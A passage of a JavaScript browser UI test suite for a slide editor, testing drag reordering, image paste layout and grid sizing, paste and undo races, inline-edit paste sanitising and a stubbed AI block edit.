      fire(dst, "drop", { clientX: b.left + 5, clientY: b.top + 2 });
    } finally { fire(src, "dragend"); }
    await _waitFor(() => _tidelineTitle(_tidelineRows()[0]) === before[before.length - 1], 2000).catch(() => { throw new Error("drop did not land first: " + _tidelineRows().slice(0, 2).map(_tidelineTitle) + " | want " + before[before.length - 1]); });
    // Restore: drag it back below the row that is now last.
    const f2 = _tidelineFire(new DataTransfer()); const s2 = _tidelineRows()[0]; const rows = _tidelineRows(); const d2 = rows[rows.length - 1];
    d2.scrollIntoView({ block: "nearest" }); await _wait(40);
    const b2 = d2.getBoundingClientRect();
    f2(s2, "dragstart"); f2(d2, "dragover", { clientX: b2.left + 5, clientY: b2.bottom - 2 }); f2(d2, "drop", { clientX: b2.left + 5, clientY: b2.bottom - 2 }); f2(s2, "dragend");
    await _waitFor(() => JSON.stringify(_tidelineRows().map(_tidelineTitle)) === JSON.stringify(before), 2000).catch(() => { throw new Error("restore failed: " + _tidelineRows().map(_tidelineTitle).slice(-3)); });
  })},
  { name: "Drag near the bottom scrolls down to the end and stops there", fn: () => _tidelineTocDrag(async (sc) => {
    sc.scrollTop = 0; await _wait(60);
    const src = _tidelineRows()[0]; const r = sc.getBoundingClientRect(); const x = r.left + r.width / 2;
    const end = () => sc.scrollTop >= sc.scrollHeight - sc.clientHeight - 1;
    const fire = _tidelineFire(new DataTransfer());
    fire(src, "dragstart");
    try {
      if (!(await _tidelineHold(sc, fire, x, r.bottom - 3, end, 6000))) throw new Error("did not reach the end: " + sc.scrollTop);
      const at = sc.scrollTop; await _wait(120);
      if (sc.scrollTop !== at) throw new Error("scrolled past the end");
    } finally { fire(src, "dragend"); }
  })},
  { name: "Scroll stops on dragend (Escape), on drop, in the middle and without a drag", fn: () => _tidelineTocDrag(async (sc) => {
    const r = sc.getBoundingClientRect(); const x = r.left + r.width / 2;
    const mid = Math.floor((sc.scrollHeight - sc.clientHeight) / 2);
    const still = async () => { const a = sc.scrollTop; await _wait(150); return sc.scrollTop === a; };
    // No drag active: an edge dragover does nothing.
    sc.scrollTop = mid; await _wait(40);
    const fire0 = _tidelineFire(new DataTransfer());
    fire0(sc, "dragover", { clientX: x, clientY: r.bottom - 3 });
    if (!(await still()) || sc.scrollTop !== mid) throw new Error("scrolled without a drag");
    const src = _tidelineRows()[0];
    for (const endType of ["dragend", "drop"]) {
      sc.scrollTop = mid; await _wait(40);
      const fire = _tidelineFire(new DataTransfer());
      fire(src, "dragstart");
      try {
        fire(sc, "dragover", { clientX: x, clientY: r.bottom - 3 });
        await _wait(80);
        if (sc.scrollTop === mid) throw new Error("edge did not scroll");
        fire(endType === "drop" ? document.body : src, endType);
        if (!(await still())) throw new Error("still scrolls after " + endType);
        // Pointer back in the middle: no scroll.
        if (endType === "dragend") {
          fire(src, "dragstart"); sc.scrollTop = mid; await _wait(40);
          fire(sc, "dragover", { clientX: x, clientY: r.top + r.height / 2 });
          if (!(await still()) || sc.scrollTop !== mid) throw new Error("middle scrolls");
        }
      } finally { fire(src, "dragend"); }
    }
  })},
]);

// ── Sprint tideline (CR22-CR25): image paste placement stress test ──────
// Pastes 1-4 images of mixed aspect (wide 3:1, 16:9, square, tall 9:16) through
// the real paste handler onto (a) an empty slide, (b) a heading slide and (c) a
// heading + text + credit slide, then measures the rendered boxes.
const _tlAspects = { wide: [900, 300, "#3b82f6"], hd: [1280, 720, "#10b981"], sq: [600, 600, "#f59e0b"], tall: [450, 800, "#ef4444"] };
const _tlBases = {
  a: [],
  b: [{ type: "heading", text: "TL heading only" }],
  c: [{ type: "heading", text: "TL heading text credit" }, { type: "text", text: "Short body text that explains the pictures." }, { type: "text", text: "Credit: Example Author, 16 Jun 2025", size: "sm" }],
};
const _tlPaste = async (kind) => {
  const [w, h, color] = _tlAspects[kind];
  const cv = document.createElement("canvas"); cv.width = w; cv.height = h;
  const g = cv.getContext("2d"); g.fillStyle = color; g.fillRect(0, 0, w, h);
  const blob = await new Promise((r) => cv.toBlob(r, "image/png"));
  const dt = new DataTransfer(); dt.items.add(new File([blob], `${kind}.png`, { type: "image/png" }));
  _mrdViewport().dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
};
const _tlMeasure = () => {
  const vp = _mrdViewport(); const v = vp.getBoundingClientRect(); const s = v.width / 960;
  const outside = Array.from(vp.querySelectorAll("[data-block-type]")).filter((el) => el.dataset.blockType !== "image").map((el) => el.getBoundingClientRect())
    .filter((r) => r.left < v.left - 1 || r.top < v.top - 1 || r.right > v.right + 1 || r.bottom > v.bottom + 1);
  const imgs = Array.from(vp.querySelectorAll("img")).map((im) => {
    const r = im.getBoundingClientRect(); const k = Math.min(r.width / im.naturalWidth, r.height / im.naturalHeight);
    return { w: im.naturalWidth * k / s, h: im.naturalHeight * k / s, cx: (r.left + r.width / 2 - v.left) / s };
  });
  const grid = vp.querySelector("[data-testid='image-grid']");
  return { outside: outside.length, imgs, area: imgs.reduce((a, i) => a + i.w * i.h, 0) / (960 * 540), cols: grid ? Number(grid.getAttribute("data-image-cols")) : null };
};
const _tlCase = async (base, kinds, extra, probe) => {
  const past = _hooks().getHistoryCounts ? _hooks().getHistoryCounts().past : 0;
  await _mrdInject(_tlBases[base], { layout: undefined, contentFlex: undefined, imageFlex: undefined, imageCols: undefined, ...(extra || {}) }, (vp) => vp);
  for (let k = 0; k < kinds.length; k++) {
    await _tlPaste(kinds[k]);
    await _waitFor(() => Array.from(_mrdViewport().querySelectorAll("img")).filter((im) => im.complete && im.naturalWidth > 0).length >= k + 1, 4000);
  }
  // Let the fit pass, the aspect cache and the grid box settle.
  await _wait(500); await _mrdFrame();
  const m = _tlMeasure();
  const label = `${base}:${kinds.join("+")}`;
  if (m.outside) throw new Error(`${label}: ${m.outside} non-image block(s) outside the 960x540 canvas`);
  if (m.imgs.length !== kinds.length) throw new Error(`${label}: ${m.imgs.length}/${kinds.length} images rendered`);
  if (m.imgs.some((i) => !(i.h > 20 && i.w > 20))) throw new Error(`${label}: an image is collapsed (${m.imgs.map((i) => `${i.w.toFixed(0)}x${i.h.toFixed(0)}`).join(" ")})`);
  if (probe) m.probe = await probe(m, label);
  await _mrdUndoTo(past);
  return m;
};

uiSuite("tideline-CR22-CR25 image placement", [
  { name: "CR22: one image on an empty slide that kept a split layout fills the slide, not one half", fn: async () => {
    for (const layout of ["image-right", "image-left"]) {
      const m = await _tlCase("a", ["tall"], { layout });
      const cx = m.imgs[0].cx;
      if (Math.abs(cx - 480) > 24) throw new Error(`${layout}: image centre x=${cx.toFixed(0)} (expected near 480)`);
      if (m.imgs[0].h < 500) throw new Error(`${layout}: tall image height ${m.imgs[0].h.toFixed(0)} does not fill the slide`);
    }
  }},
  { name: "CR24: a wide image fills the free width (solo and under a heading)", fn: async () => {
    for (const base of ["a", "b", "c"]) {
      const m = await _tlCase(base, ["wide"]);
      if (m.imgs[0].w < 800) throw new Error(`${base}: wide image is only ${m.imgs[0].w.toFixed(0)}px wide`);
    }
  }},
  { name: "CR22/CR24: single images of every aspect use the free area well", fn: async () => {
    const minArea = { a: 0.3, b: 0.18, c: 0.15 };
    for (const base of ["a", "b", "c"]) for (const kind of ["wide", "hd", "sq", "tall"]) {
      const m = await _tlCase(base, [kind]);
      if (m.area < minArea[base]) throw new Error(`${base}:${kind}: image covers ${(m.area * 100).toFixed(0)}% of the slide`);
    }
  }},
  { name: "CR23: three images pick their grid by aspect ratio", fn: async () => {
    for (const base of ["a", "b"]) {
      const tall = await _tlCase(base, ["tall", "tall", "tall"]);
      if (tall.cols !== 3) throw new Error(`${base}: 3 tall images use ${tall.cols} columns (expected one row of 3)`);
      const wide = await _tlCase(base, ["wide", "wide", "wide"]);
      if (!(wide.cols < 3)) throw new Error(`${base}: 3 wide images still use ${wide.cols} columns`);
    }
    const c = await _tlCase("c", ["wide", "wide", "wide"]);
    if (!(c.cols < 3)) throw new Error(`c: 3 wide images still use ${c.cols} columns`);
  }},
  { name: "CR25: 2-4 mixed images never push text off the slide", fn: async () => {
    for (const base of ["a", "b", "c"]) for (const kinds of [["wide", "tall"], ["hd", "hd"], ["wide", "sq", "tall"], ["wide", "hd", "sq", "tall"]]) {
      await _tlCase(base, kinds);
    }
  }},
  { name: "CR25: a tall image between a heading and a credit line yields its height", fn: async () => {
    const marker = "TL CR25 credit";
    const src = _mrdSvg(338, 600, "ef4444");
    for (const body of [[], [{ type: "text", text: "A long paragraph of body text. ".repeat(14) }]]) {
      await _mrdInject([{ type: "heading", text: "TL CR25" }, ...body, { type: "image", src }, { type: "text", text: marker }], { layout: undefined }, (vp) => vp?.textContent.includes(marker) && vp.querySelector("img")?.naturalWidth > 0 ? vp : null);
      await _wait(400);
      const m = _tlMeasure();
      if (m.outside) throw new Error(`${body.length ? "heavy" : "plain"}: ${m.outside} text block(s) outside the canvas`);
      const credit = Array.from(_mrdViewport().querySelectorAll("[data-block-type='text']")).find((el) => el.textContent.includes(marker));
      const vr = _mrdViewport().getBoundingClientRect(), cr = credit.getBoundingClientRect();
      if (cr.bottom > vr.bottom - 4) throw new Error(`credit line is clipped (bottom ${(cr.bottom - vr.bottom).toFixed(1)}px past the slide)`);
      if (m.imgs[0].h < 100) throw new Error(`image collapsed to ${m.imgs[0].h.toFixed(0)}px`);
    }
  }},
  { name: "CR24/CR25: small icons and logos are never upscaled past 2x natural size", fn: async () => {
    const png = (w, h, color) => { const cv = document.createElement("canvas"); cv.width = w; cv.height = h; const g = cv.getContext("2d"); g.fillStyle = color; g.fillRect(0, 0, w, h); return cv.toDataURL("image/png"); };
    const icon = png(32, 32, "#3b82f6"), logo = png(64, 64, "#f59e0b"), hd = png(1280, 720, "#10b981"), wide = png(900, 300, "#ef4444");
    const cases = [
      ["icon alone", [{ type: "image", src: icon }], [32]],
      ["icon under a heading", [{ type: "heading", text: "TL icon" }, { type: "image", src: icon }], [32]],
      ["logo in a 3-image grid", [{ type: "heading", text: "TL logo" }, { type: "image", src: logo }, { type: "image", src: hd }, { type: "image", src: wide }], [64, 1280, 900]],
    ];
    for (const [label, blocks, naturals] of cases) {
      const past = _hooks().getHistoryCounts ? _hooks().getHistoryCounts().past : 0;
      await _mrdInject(blocks, { layout: undefined, imageCols: undefined }, (vp) => { const ims = Array.from(vp?.querySelectorAll("img") || []); return ims.length === naturals.length && ims.every((im) => im.complete && im.naturalWidth > 0) ? vp : null; });
      await _wait(300); await _mrdFrame();
      const m = _tlMeasure();
      if (m.outside) throw new Error(`${label}: ${m.outside} block(s) outside the canvas`);
      m.imgs.forEach((im, k) => { if (im.w > naturals[k] * 2 + 1) throw new Error(`${label}: image ${k} shown ${im.w.toFixed(0)}px wide (natural ${naturals[k]})`); });
      if (label === "icon alone" && Math.abs(m.imgs[0].cx - 480) > 4) throw new Error(`icon alone is not centered (cx ${m.imgs[0].cx.toFixed(0)})`);
      await _mrdUndoTo(past);
    }
  }},
  { name: "CR23: sequential pastes pick the layout with the larger image area", fn: async () => {
    // After each paste, render the same images in the other layout (split <->
    // stacked) and measure it. The chosen layout must show at least as much
    // image area (3% measurement tolerance) and keep all text on the slide.
    const alt = async (m, label) => {
      const vp = _mrdViewport();
      const split = !!vp.querySelector("[data-split-image]");
      const srcs = Array.from(vp.querySelectorAll("img")).map((im) => im.getAttribute("src"));
      const n = srcs.length, last = m.imgs[n - 1];
      const [cf, imf] = pasteSplitFlex(n, last.w / last.h);
      await _mrdInject([..._tlBases.c, ...srcs.map((src) => ({ type: "image", src }))], split ? { layout: undefined, contentFlex: undefined, imageFlex: undefined, imageCols: undefined } : { layout: "image-right", contentFlex: cf, imageFlex: imf, imageCols: undefined },
        (v) => (!!v?.querySelector("[data-split-image]")) !== split && Array.from(v.querySelectorAll("img")).filter((im) => im.complete && im.naturalWidth > 0).length === n ? v : null);
      await _wait(400); await _mrdFrame();
      const a = _tlMeasure();
      if (m.area < a.area * 0.97) throw new Error(`${label}: ${split ? "split" : "stack"} shows ${(m.area * 100).toFixed(1)}% but ${split ? "stack" : "split"} would show ${(a.area * 100).toFixed(1)}%`);
      return split;
    };
    for (const [kind, max] of [["sq", 4], ["wide", 3], ["tall", 3]]) for (let n = 1; n <= max; n++) await _tlCase("c", Array(n).fill(kind), undefined, alt);
    // The reported case: 3 squares on heading+text+credit must not stay in a split.
    const three = await _tlCase("c", ["sq", "sq", "sq"], undefined, async () => !!_mrdViewport().querySelector("[data-split-image]"));
    if (three.probe) throw new Error("3 squares stayed in a side split");
  }},
  { name: "CR23: a split the author set stays a split on later pastes", fn: async () => {
    const m = await _tlCase("c", ["sq", "sq", "sq"], { layout: "image-left" }, async () => !!_mrdViewport().querySelector("[data-split-image]"));
    if (!m.probe) throw new Error("author image-left split was replaced");
  }},
  { name: "CR24: a large 1600x900 image alone still fills the slide width", fn: async () => {
    const cv = document.createElement("canvas"); cv.width = 1600; cv.height = 900; cv.getContext("2d").fillRect(0, 0, 1600, 900);
    const past = _hooks().getHistoryCounts ? _hooks().getHistoryCounts().past : 0;
    await _mrdInject([{ type: "image", src: cv.toDataURL("image/png") }], { layout: undefined }, (vp) => vp?.querySelector("img")?.naturalWidth > 0 ? vp : null);
    await _wait(300); await _mrdFrame();
    const m = _tlMeasure();
    await _mrdUndoTo(past);
    if (m.imgs[0].w < 960 * 0.9) throw new Error(`1600x900 image is only ${m.imgs[0].w.toFixed(0)}px wide`);
  }},
  { name: "paste burst: 3 and 5 rapid image pastes (0/50/150 ms apart) all land in order, one undo step each", fn: async () => {
    const counts = () => _hooks().getHistoryCounts().past;
    for (const n of [3, 5]) for (const gap of [0, 50, 150]) {
      const label = `${n} pastes ${gap}ms apart`, mark = `TL-BURST-${n}-${gap}`;
      const past = counts();
      await _mrdInject([{ type: "heading", text: mark }], { layout: undefined, contentFlex: undefined, imageFlex: undefined, imageCols: undefined }, (vp) => vp?.textContent.includes(mark) && !vp.querySelector("img") ? vp : null);
      const rows = _m1RowTitles().length;
      // Distinct widths (natural size is kept) mark the paste order.
      const widths = Array.from({ length: n }, (_, k) => 120 + 60 * k);
      const blobs = await Promise.all(widths.map((w, k) => { const cv = document.createElement("canvas"); cv.width = w; cv.height = 90; const g = cv.getContext("2d"); g.fillStyle = _tlColors[k % 5]; g.fillRect(0, 0, w, 90); return new Promise((r) => cv.toBlob(r, "image/png")); }));
      for (let k = 0; k < n; k++) {
        const dt = new DataTransfer(); dt.items.add(new File([blobs[k]], `b${k}.png`, { type: "image/png" }));
        _mrdViewport().dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
        if (gap) await _wait(gap);
      }
      let got = [];
      try { await _waitFor(() => { const vp = _mrdViewport(); got = Array.from(vp?.querySelectorAll("img") || []).filter((im) => im.complete && im.naturalWidth > 0).map((im) => im.naturalWidth); return got.length >= n && vp.textContent.includes(mark) ? vp : null; }, 8000); } catch { /* reported below */ }
      await _wait(200);
      const rowsAfter = _m1RowTitles().length;
      // One undo step per paste: each Ctrl+Z removes exactly the last image.
      // (Counted from the rendered slide: the history counter stops at its cap
      // in a long battery run.)
      let undoErr = null;
      if (got.length === n) {
        document.activeElement?.blur?.();
        for (let k = n - 1; k >= 0 && !undoErr; k--) {
          _key("z", { ctrlKey: true });
          const left = await _waitFor(() => { const w = Array.from(_mrdViewport()?.querySelectorAll("img") || []).map((im) => im.naturalWidth); return w.length === k ? w : null; }, 1500).catch(() => null);
          if (!left) undoErr = `undo ${n - k} did not remove exactly one image`;
          else if (left.join(",") !== widths.slice(0, k).join(",")) undoErr = `undo ${n - k} left ${left.join(",")}`;
        }
      }
      await _mrdUndoTo(past);
      if (got.length !== n) throw new Error(`${label}: ${got.length}/${n} images on the target slide`);
      if (got.join(",") !== widths.join(",")) throw new Error(`${label}: images out of paste order (${got.join(",")})`);
      if (undoErr) throw new Error(`${label}: ${undoErr}`);
      if (rowsAfter !== rows) throw new Error(`${label}: slide count changed ${rows} -> ${rowsAfter}`);
    }
  }},
  { name: "CR23 stress matrix: the pasted layout and grid show >= 85% of the best alternative (5 gate repros + 12 seeded cases; the unit matrix has all 66)", fn: async () => {
    // The last image goes through the real paste handler; the chosen result is
    // then compared, by real rendering, with the other layout (split <-> stack)
    // and with the uniform count-driven grid in the same layout.
    const fixed = [{ body: "table", aspects: [16 / 9] }, { body: "table", aspects: [16 / 9, 16 / 9] }, { body: "bullets8", aspects: [16 / 9, 16 / 9, 16 / 9, 16 / 9] }, { body: "none", aspects: [1 / 3, 16 / 9] }, { body: "none", aspects: [1 / 3, 16 / 9, 1 / 3] }];
    const cases = [...fixed, ...tidelineStressCases().filter((_, k) => k % 5 === 2).slice(0, 12)];
    let min = Infinity, worst = "";
    for (const c of cases) {
      const r = await _tlStressCase(c);
      if (r.ratio < min) { min = r.ratio; worst = r.label; }
      if (r.ratio < 0.85) throw new Error(`${r.label}: chosen ${r.detail}`);
    }
    return { cases: cases.length, min: Number(min.toFixed(3)), worst };
  }},
  { name: "paste race: deleting the slide while an image paste is pending drops the paste", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    await _mrdInject([{ type: "heading", text: "TL-RACE-A" }], { layout: undefined }, (vp) => vp?.textContent.includes("TL-RACE-A") ? vp : null);
    await _waitFor(() => _m1RowTitles().includes("TL-RACE-A"), 2000);
    const before = _m1RowTitles(), i = before.indexOf("TL-RACE-A");
    await _tlPasteBig();
    _click(_tocRows()[i].querySelector("[data-testid='toc-slide-delete']"));
    await _waitReal(2500);
    const after = _m1RowTitles();
    const want = before.filter((_, k) => k !== i).join("|");
    await _mrdUndoTo(past);
    if (after.join("|") !== want) throw new Error(`slide list after delete: ${after.join("|")} (expected ${want})`);
  }},
  { name: "paste race: Ctrl+Z right after a paste stays undone", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    await _mrdInject([{ type: "heading", text: "TL-RACE-B" }], { layout: undefined }, (vp) => vp?.textContent.includes("TL-RACE-B") ? vp : null);
    await _mrdInject([{ type: "heading", text: "TL-RACE-B-E1" }], { layout: undefined }, (vp) => vp?.textContent.includes("TL-RACE-B-E1") ? vp : null);
    await _tlPasteBig();
    document.activeElement?.blur?.();
    _key("z", { ctrlKey: true });
    await _waitReal(2500);
    const vp = _mrdViewport(), text = vp.textContent, imgs = vp.querySelectorAll("img").length;
    await _mrdUndoTo(past);
    if (text.includes("TL-RACE-B-E1") || !text.includes("TL-RACE-B")) throw new Error("the undone edit came back");
    if (imgs) throw new Error(`${imgs} image(s) added after the undo`);
  }},
  { name: "paste race: an image paste into an open inline edit keeps the typed text", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    const vp = await _mrdInject([{ type: "heading", text: "TL-RACE-C" }], { layout: undefined }, (v) => v?.textContent.includes("TL-RACE-C") ? v : null);
    const disp = Array.from(vp.querySelectorAll("[data-block-type='heading'] div")).find((d) => d.textContent === "TL-RACE-C" && d.style.cursor === "pointer");
    if (!disp) throw new Error("heading text is not editable");
    _click(disp);
    const ed = await _waitFor(() => vp.querySelector("[data-block-type='heading'] [contenteditable]"), 1500);
    ed.focus();
    const sel = window.getSelection(); sel.selectAllChildren(ed); sel.collapseToEnd();
    document.execCommand("insertText", false, "-TYPED");
    const cv = document.createElement("canvas"); cv.width = 64; cv.height = 64;
    const blob = await new Promise((r) => cv.toBlob(r, "image/png"));
    const dt = new DataTransfer(); dt.items.add(new File([blob], "c.png", { type: "image/png" }));
    ed.dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
    await _waitReal(1200);
    const stillEditing = document.activeElement === ed;
    ed.blur();
    await _wait(300);
    const text = _mrdViewport().textContent, imgs = _mrdViewport().querySelectorAll("img").length;
    await _mrdUndoTo(past);
    if (!stillEditing) throw new Error("the paste closed the inline edit");
    if (!text.includes("TL-RACE-C-TYPED")) throw new Error("typed text was dropped");
    if (imgs) throw new Error("the paste into the inline edit added an image");
  }},
], { setup: _selectFirstModule });

// ── Review fixes: app markers, inline paste, cols AI edit, review cycle,
// string checklist items ──
const _rfxPast = () => (_hooks().getHistoryCounts ? _hooks().getHistoryCounts().past : 0);
// A node inside the slide content with an app marker stands in for deck markup
// that carries one (the sanitizer drops them; this checks the app does not trust them).
const _rfxPlant = (attrs, style) => {
  const host = _$("[data-vela-slide-content]");
  if (!host) throw new Error("no slide content to plant a marker in");
  const n = document.createElement("div");
  for (const [k, v] of Object.entries(attrs)) n.setAttribute(k, v);
  if (style) n.style.cssText = style;
  host.appendChild(n);
  return n;
};
uiSuite("review-fix-editor", [
  { name: "S1: app markers inside slide content do not change Esc or fullscreen exit in Present", fn: async () => {
    const planted = [];
    try {
      document.activeElement?.blur?.(); _key("f");
      await _waitFor(() => !_$("header"), 2000);
      planted.push(_rfxPlant({ "data-vela-modal": "" }), _rfxPlant({ "data-vela-zoom": "" }));
      _key("Escape");
      await _waitFor(() => _$("header"), 2000).catch(() => { throw new Error("Esc did not leave Present (a deck marker read as an open modal)"); });
      planted.forEach((n) => n.remove()); planted.length = 0;
      document.activeElement?.blur?.(); _key("f");
      await _waitFor(() => !_$("header"), 2000);
      planted.push(_rfxPlant({ "data-vela-zoom": "" }));
      document.dispatchEvent(new Event("fullscreenchange"));
      await _waitFor(() => _$("header"), 2000).catch(() => { throw new Error("browser fullscreen exit kept Present (a deck marker read as an open zoom)"); });
    } finally {
      planted.forEach((n) => n.remove());
      await _exitFullscreen();
    }
  }},
  { name: "S1: an editor-overlay marker inside slide content does not move the block toolbar", fn: async () => {
    const past = _rfxPast();
    let plant = null;
    try {
      await _mrdInject([{ type: "heading", text: "RFX toolbar", size: "2xl" }], null, (vp) => vp && vp.querySelector("[data-block-type='heading']"));
      const barRect = async () => {
        // Query the block each time: the slide can re-mount it after the inject.
        await _wait(150);
        const el = _mrdViewport().querySelector("[data-block-type='heading']");
        await _mrdHover(el);
        const bar = await _waitFor(() => el.querySelector("[data-testid='block-hover-toolbar']"), 1500);
        await _mrdFrame();
        const r = bar.getBoundingClientRect();
        await _mrdUnhover(el);
        return r;
      };
      const before = await barRect();
      plant = _rfxPlant({ "data-editor-overlay": "deck" }, "position:absolute;inset:0;pointer-events:none");
      const after = await barRect();
      if (Math.abs(after.left - before.left) > 1) throw new Error(`toolbar moved ${Math.round(before.left - after.left)}px for a marker in slide content`);
    } finally {
      plant?.remove();
      await _mrdUndoTo(past);
    }
  }},
  { name: "S3: paste into an inline text editor inserts plain text only", fn: async () => {
    const past = _rfxPast();
    try {
      await _mrdInject([{ type: "heading", text: "RFX paste", size: "2xl" }], null, (vp) => vp?.textContent.includes("RFX paste") ? vp : null);
      _click(await _waitFor(() => _tlEditNode("RFX paste"), 2000));
      const ed = await _waitFor(() => _$("[contenteditable='true']", _mrdViewport()), 1500);
      const dt = new DataTransfer();
      dt.setData("text/html", "<b>RFX-RICH</b><img src='data:image/gif;base64,R0lGODlhAQABAAAAACw='>");
      dt.setData("text/plain", "RFX-PLAIN");
      const ev = new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true });
      ed.dispatchEvent(ev);
      await _mrdFrame();
      if (!ev.defaultPrevented) throw new Error("the inline editor left the paste to the browser (rich paste)");
      if (ed.querySelector("img, b")) throw new Error("rich markup reached the inline editor");
      if (!ed.textContent.includes("RFX-PLAIN")) throw new Error(`plain text was not inserted (got "${ed.textContent}")`);
      _key("Escape");
    } finally {
      document.activeElement?.blur?.();
      await _mrdUndoTo(past);
    }
  }},
  { name: "E1: AI block edit on a two-column block writes back to that column", fn: async () => {
    const past = _rfxPast();
    const orig = { ready: window.__velaAgentReady, send: window.__velaAgentSend, gate: window.__velaTrustGate };
    try {
      window.__velaAgentReady = true;
      window.__velaTrustGate = null;
      window.__velaAgentSend = async () => JSON.stringify({ type: "text", text: "RFX-AI-LEFT" });
      const sel = "[data-cols-side='left'] [data-block-type='text']";
      const el = await _mrdInject([], { layout: "cols", L: [{ type: "text", text: "RFX left" }], R: [{ type: "text", text: "RFX right" }] }, (vp) => vp && vp.querySelector(sel));
      await _mrdHover(el);
      _click(await _waitFor(() => el.querySelector("[data-testid='block-hover-toolbar'] button[title='Edit this block with AI']"), 2000));
      const inp = await _waitFor(() => _$("[data-testid='block-ai-popup'] input", _mrdViewport()), 2000);
      _mrdSetRange(inp, "make it say RFX-AI-LEFT");
      await _mrdFrame();
      inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      await _waitFor(() => _hooks().getCurrentSlideForTest?.()?.L?.[0]?.text === "RFX-AI-LEFT", 4000)
        .catch(() => { throw new Error("the AI edit did not reach the left column block"); });
      const s = _hooks().getCurrentSlideForTest();
      if ((s.blocks || []).length) throw new Error("the AI edit added a block to the main blocks list");
      if (s.R?.[0]?.text !== "RFX right") throw new Error("the AI edit changed the right column");
    } finally {
      window.__velaAgentReady = orig.ready; window.__velaAgentSend = orig.send; window.__velaTrustGate = orig.gate;
      await _wait(300);
      await _mrdUndoTo(past);
    }
  }},
  { name: "E6: review cycle steps within the current module when its lane is collapsed", fn: async () => {
    if (_tocRows().length < 2) throw new Error("need >=2 slide rows");
    const hooks = _hooks();
    if (typeof hooks.toggleSelectedLaneForTest !== "function") throw new Error("toggleSelectedLaneForTest hook missing");
    const cyc = () => _$("[data-testid='review-cycle-toggle']");
    let collapsed = false;
    try {
      await _m1ClickRow(0);
      const start = hooks.getSelection();
      const reviewed = hooks.getCurrentSlideForTest?.();
      if (!start || start.slideIdx !== 0 || !reviewed) throw new Error("could not select slide 1");
      collapsed = hooks.toggleSelectedLaneForTest(); await _mrdFrame();
      _click(cyc());
      await _waitFor(() => cyc()?.getAttribute("aria-pressed") === "true", 1500);
      document.activeElement?.blur?.();
      _key("ArrowRight");
      await _waitFor(() => { const s = hooks.getSelection(); return s && s.itemId === start.itemId && s.slideIdx === 1; }, 1500)
        .catch(() => { const s = hooks.getSelection(); throw new Error(`ArrowRight left the module or jumped (now ${s?.itemId === start.itemId ? "same" : "other"} module, slide ${s?.slideIdx})`); });
    } finally {
      if (cyc()?.getAttribute("aria-pressed") === "true") _click(cyc());
      if (collapsed) hooks.toggleSelectedLaneForTest();
      await _mrdFrame();
      await _m1ClickRow(0).catch(() => {});
    }
  }},
  { name: "E10: string checklist items edit inline; untouched items stay strings", fn: async () => {
    const past = _rfxPast();
    try {
      await _mrdInject([{ type: "checklist", items: ["RFX alpha", "RFX beta", "RFX gamma"] }], null, (vp) => vp?.textContent.includes("RFX gamma") ? vp : null);
      await _wait(150); // the slide can re-mount its blocks just after the inject
      await _tlEdit("PENDING", "done", "DONE");
      await _tlEdit("RFX beta", "RFX beta edited");
      const items = _hooks().getCurrentSlideForTest()?.blocks?.[0]?.items || [];
      if (items[0]?.text !== "RFX alpha" || items[0]?.status !== "done") throw new Error(`label edit on a string item gave ${JSON.stringify(items[0])}`);
      if (items[1]?.text !== "RFX beta edited") throw new Error(`text edit on a string item gave ${JSON.stringify(items[1])}`);
      if (items[2] !== "RFX gamma") throw new Error(`an untouched item changed form: ${JSON.stringify(items[2])}`);
    } finally {
      await _mrdUndoTo(past);
    }
  }},
], { setup: _editorSetup });

// Helpers for the CR23 stress matrix and the paste-race tests above.
const _tlColors = ["#3b82f6", "#10b981", "#f59e0b", "#ef4444", "#8b5cf6"];
const _tlCanvas = (a, k) => { const cv = document.createElement("canvas"); cv.height = 300; cv.width = Math.max(1, Math.round(300 * a)); const g = cv.getContext("2d"); g.fillStyle = _tlColors[k % 5]; g.fillRect(0, 0, cv.width, cv.height); return cv; };
const _tlPasteCanvas = async (cv) => {
  const blob = await new Promise((r) => cv.toBlob(r, "image/png"));
  const dt = new DataTransfer(); dt.items.add(new File([blob], "p.png", { type: "image/png" }));
  _mrdViewport().dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
};
const _tlPasteBig = async () => { const cv = document.createElement("canvas"); cv.width = 3000; cv.height = 2000; cv.getContext("2d").fillRect(0, 0, 3000, 2000); await _tlPasteCanvas(cv); };
const _tlLoaded = (vp) => Array.from(vp?.querySelectorAll("img") || []).filter((im) => im.complete && im.naturalWidth > 0).length;
const _tlStressMeasure = () => {
  const vp = _mrdViewport(), v = vp.getBoundingClientRect(), s = v.width / 960, off = [];
  vp.querySelectorAll("[data-block-type]").forEach((el) => {
    if (el.dataset.blockType === "image") return;
    const r = el.getBoundingClientRect();
    if (r.width && (r.left < v.left - 1 || r.top < v.top - 1 || r.right > v.right + 1 || r.bottom > v.bottom + 1)) off.push(el.dataset.blockType);
  });
  const imgs = Array.from(vp.querySelectorAll("img")).map((im) => {
    const r = im.getBoundingClientRect(), k = Math.min(r.width / im.naturalWidth, r.height / im.naturalHeight);
    const w = im.naturalWidth * k, h = im.naturalHeight * k, cx = r.left + r.width / 2, cy = r.top + r.height / 2;
    if (cx - w / 2 < v.left - 1 || cx + w / 2 > v.right + 1 || cy - h / 2 < v.top - 1 || cy + h / 2 > v.bottom + 1) off.push("image");
    return { w: w / s, h: h / s, scale: k / s, src: im.getAttribute("src") };
  });
  const grid = vp.querySelector("[data-testid='image-grid']");
  return { off, imgs, area: imgs.reduce((t, i) => t + i.w * i.h, 0), split: !!vp.querySelector("[data-split-image]"), cols: grid ? Number(grid.getAttribute("data-image-cols")) : 1 };
};
const _tlStressCase = async (c) => {
  const n = c.aspects.length, body = TL_STRESS_BODIES[c.body];
  const label = `${c.body}:[${c.aspects.map((a) => a.toFixed(2)).join(",")}]`;
  const past = _hooks().getHistoryCounts().past;
  const base = { layout: undefined, contentFlex: undefined, imageFlex: undefined, imageCols: undefined };
  const settle = async () => { await _wait(350); await _mrdFrame(); };
  try {
